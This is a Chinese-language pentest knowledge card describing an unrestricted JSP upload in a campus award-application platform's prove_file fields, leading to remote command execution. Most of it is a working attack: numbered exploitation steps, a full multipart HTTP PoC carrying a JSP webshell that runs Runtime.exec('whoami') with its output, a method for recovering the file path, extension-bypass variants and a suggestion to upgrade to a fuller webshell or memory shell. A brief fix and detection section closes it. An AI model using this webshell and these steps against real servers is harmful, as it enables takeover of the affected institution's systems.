---
id: web-generic-file-upload-school-award-provefile-id-jsp-upload
title: 校园获奖申报附件上传未校验后缀：prove_file 直接落盘 static/provefile 为 JSP，凭记录 id 经 viewPage 取回路径执行
type: scenario
domain: web
path: web/generic/file-upload
technique: school-award-provefile-unrestricted-jsp-upload-id-path
aliases:
- 获奖申报任意文件上传
- prove_file1 JSP 上传
- static/provefile JSP 解析
- 上传返回 id 回查路径
- 校园平台 getshell
tags:
- web
- file-upload
- unrestricted-upload
- jsp
- webshell
- spring
- tomcat
- award-platform
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V738
  verified_at: '2026-11-14T07:50:44+08:00'
  notes: 已对照原文与截图核对：prove_file1 上传 test.jsp，响应 {"success":true,"msg":"3122"}；viewPage?id=3122 返回 static/provefile/test666202211161200002022111609464301.jsp；GET 该 JSP 回显 <pre>csp\csp</pre>，闭环成立。修正：PoC 中 downloadFile 链接的文件名与 viewPhoto/GET 行不一致，已统一为截图中的同一文件名。未复跑 PoC。
---

## 一句话结论

校园获奖申报的「证明材料」上传字段 `prove_file1/2/3` 不校验扩展名与内容类型，任意 JSP 会以原文件名落盘到 Web 根目录下的 `static/provefile/`；虽然上传响应不返回路径，但会返回记录 `id`，再用同一业务的 `/studentaward/viewPage?id=<id>`（详情页）即可读到附件链接，直接访问该 JSP 由 Tomcat 解析执行，响应回显 `Runtime.exec` 结果，完成任意命令执行。

## 原理

- **上传入口**：申报编辑接口 `POST /studentaward/edit` 是 multipart 表单，除业务字段外还有 `prove_file1`、`prove_file2`、`prove_file3` 三个文件字段。服务端只做保存，没有扩展名白名单、MIME/魔术字节校验，也没有把上传目录设为不可执行。
- **落盘位置与命名**：文件保存到 `webapps/ROOT/static/provefile/`，文件名由「用户名 + 时间戳 + 随机数 + 原文件名」拼接（示例 `test666202211161200002022111609464301.jsp`），保留了 `.jsp` 后缀。
- **为什么 static 目录里的 JSP 能执行**：Tomcat 按扩展名把 `*.jsp` 请求交给 JspServlet，与目录名是否叫 `static` 无关；只要文件位于 `webapps/ROOT` 下且可被请求，就会被当作 JSP 编译执行（若前端/网关只按目录做静态缓存，也不会阻止直接访问后端）。
- **路径获取**：上传响应只返回 `{"success":true,"msg":"3122"}`（记录 id），不返回文件路径。但 `viewPage` 详情接口会把附件渲染成 `javascript:viewPhoto('static/provefile/....jsp')` 与 `downloadFile('static/provefile/....jsp')` 链接，于是「上传拿 id → viewPage 拿路径」即可拼出 webshell 地址。
- **危害**：JSP 中的 `Runtime.getRuntime().exec("whoami")` 回显 `csp\csp`，证明以 Tomcat 进程权限任意命令执行；结合前一步的 IDOR，低权用户即可完成上传—取路径—执行闭环。

## 触发条件

- 目标存在申报/附件上传功能，文件字段（示例 `prove_file1/2/3`）被服务端直接保存，未校验扩展名/类型。
- 上传目录位于 Web 根目录且容器会解析 JSP（Tomcat 等），或存在解析漏洞配置。
- 上传响应返回可用于回查记录的 id，且详情接口会把附件路径渲染出来（本例经 IDOR 也可读任意记录）。
- 攻击者拥有可提交申报的低权限账号（或上传接口本身未鉴权）。

## 利用步骤

1. 正常新增/编辑申报并上传一个合法附件，抓 multipart 请求，确认文件字段名与业务参数。
2. 将文件内容换成 JSP（如执行 `whoami` 并打印输出），文件名改为 `test.jsp`，`Content-Type` 可保持 `application/octet-stream`，重放上传。
3. 记录响应中的记录 id（示例 `msg":"3122"`）。
4. 请求 `POST /studentaward/viewPage?id=3122`，在返回 HTML 中搜索 `static/provefile/`，取出附件文件名（形如 `test666202211161200002022111609464301.jsp`）。
5. 访问 `GET /static/provefile/<文件名>`，确认 JSP 执行并回显命令结果；随后可换成功能更完整的 webshell/内存马。
6. 若路径不可直接读出，可结合任意文件下载报错、目录列举或按「用户名+时间戳」规律猜测文件名。

## PoC

```http
POST /studentaward/edit?id=3122 HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryuBYSg5rRJpBWsBc

------WebKitFormBoundaryuBYSg5rRJpBWsBc
Content-Disposition: form-data; name="createRealName"

测试用户
------WebKitFormBoundaryuBYSg5rRJpBWsBc
Content-Disposition: form-data; name="createUserName"

test666
------WebKitFormBoundaryuBYSg5rRJpBWsBc
Content-Disposition: form-data; name="prove_file1"; filename="test.jsp"
Content-Type: application/octet-stream

<%
  java.io.InputStream input = Runtime.getRuntime().exec("whoami").getInputStream();
  int len = -1;
  byte[] bytes = new byte[2048];
  out.print("<pre>");
  while ((len = input.read(bytes)) != -1) {
      out.println(new String(bytes));
  }
  out.print("</pre>");
%>
------WebKitFormBoundaryuBYSg5rRJpBWsBc--
```

```http
# 响应：{"success":true,"msg":"3122","obj":null}

POST /studentaward/viewPage?id=3122 HTTP/1.1
# 响应 HTML 片段：
# <a href="javascript:viewPhoto('static/provefile/test666202211161200002022111609464301.jsp')">
# <a href="javascript:downloadFile('static/provefile/test666202211161200002022111609464301.jsp')">

GET /static/provefile/test666202211161200002022111609464301.jsp HTTP/1.1
# 响应：<pre>csp\csp</pre>
```

## 变体与关联

- **字段与后缀变体**：`prove_file1/2/3` 任一字段都可尝试；后缀可换 `.jspx`、`.jspf`、大小写/双后缀，取决于容器与 WAF 规则。
- **路径回显变体**：详情页、下载接口、报错页、前端 JS 都可能泄露上传路径；本例用 `viewPage` + 记录 id。
- **关联**：[[web-generic-auth-school-award-id-param-idor-crud]]（同平台 IDOR，可读任意记录的附件路径）、[[web-generic-file-inclusion-school-award-downloadfile-filename-type-traversal]]（同平台任意文件下载，可读配置与源码）；通用上传绕过见 file-upload 目录下黑名单/Content-Type/解析类卡片。
- **边界**：上传目录禁止脚本执行（如 Tomcat 配置 `readonly`/去掉 JSP servlet 映射、Nginx 静态直出）、服务端做了扩展名+内容双重校验、或文件被重命名为无后缀时失效。

## 检测与防御

- **修复**：上传接口做扩展名白名单（仅允许 pdf/jpg/png 等）、校验文件头与 MIME，重命名为随机无后缀或固定非可执行后缀；上传目录置于 Web 根之外，或配置为不可执行。
- **容器加固**：Tomcat 对上传目录禁用 JSP 解析（独立 Context、`<security-constraint>` 或前置 Nginx 仅静态返回）；最小权限运行 Tomcat。
- **检测**：multipart 请求中 `filename` 出现 `.jsp/.jspx/.php` 等脚本后缀；`static/provefile` 下出现脚本文件的 GET 访问与 200 响应；与应用无关的 `whoami`/命令执行流量与异常进程。
- **审计**：检查所有文件字段是否复用同一保存函数、是否存在「只改后缀不校验内容」的伪防护。
